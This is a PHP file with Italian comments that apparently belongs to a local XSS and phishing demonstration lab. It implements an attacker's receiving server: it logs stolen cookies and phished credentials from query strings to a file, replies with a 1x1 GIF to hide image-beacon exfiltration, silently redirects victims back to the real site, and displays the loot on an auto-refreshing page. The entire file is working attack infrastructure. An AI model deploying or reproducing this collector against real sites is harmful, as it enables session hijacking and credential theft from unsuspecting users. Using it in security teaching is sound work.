<?php
// Server dell'attaccante: registra tutto quello che gli arriva nella query string
// (cookie rubati via XSS, credenziali inserite nella pagina di phishing).
$registro = __DIR__ . '/rubati.txt';
// >>> ruba
if ($_GET) {
    $riga = date('H:i:s') . '  da ' . ($_SERVER['HTTP_REFERER'] ?? '?') . '  ' . json_encode($_GET, JSON_UNESCAPED_SLASHES) . "\n";
    file_put_contents($registro, $riga, FILE_APPEND);
    if (isset($_GET['c'])) {                  // richiesta fatta da new Image(): rispondo con una GIF 1x1
        header('Content-Type: image/gif');
        exit(base64_decode('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7'));
    }
    header('Location: http://localhost:8000/index.php');   // la vittima torna sul sito vero, ignara
    exit;
}
// <<< ruba
if (isset($_POST['svuota'])) { @unlink($registro); header('Location: ruba.php'); exit; }
$dati = is_file($registro) ? file_get_contents($registro) : '';
?><!doctype html>
<html lang="it"><head><meta charset="utf-8"><title>Bottino</title>
<meta http-equiv="refresh" content="5">
<style>body{font-family:system-ui,sans-serif;max-width:60rem;margin:2rem auto;padding:0 1rem;background:#fff4f4}
pre{background:#222;color:#7f7;padding:1rem;overflow:auto}</style></head>
<body>
<h1>Registro dell'attaccante</h1>
<p>Si aggiorna ogni 5 secondi.</p>
<pre><?= htmlspecialchars($dati ?: '(ancora niente)') ?></pre>
<form method="post"><button name="svuota" value="1">Svuota il registro</button></form>
</body></html>
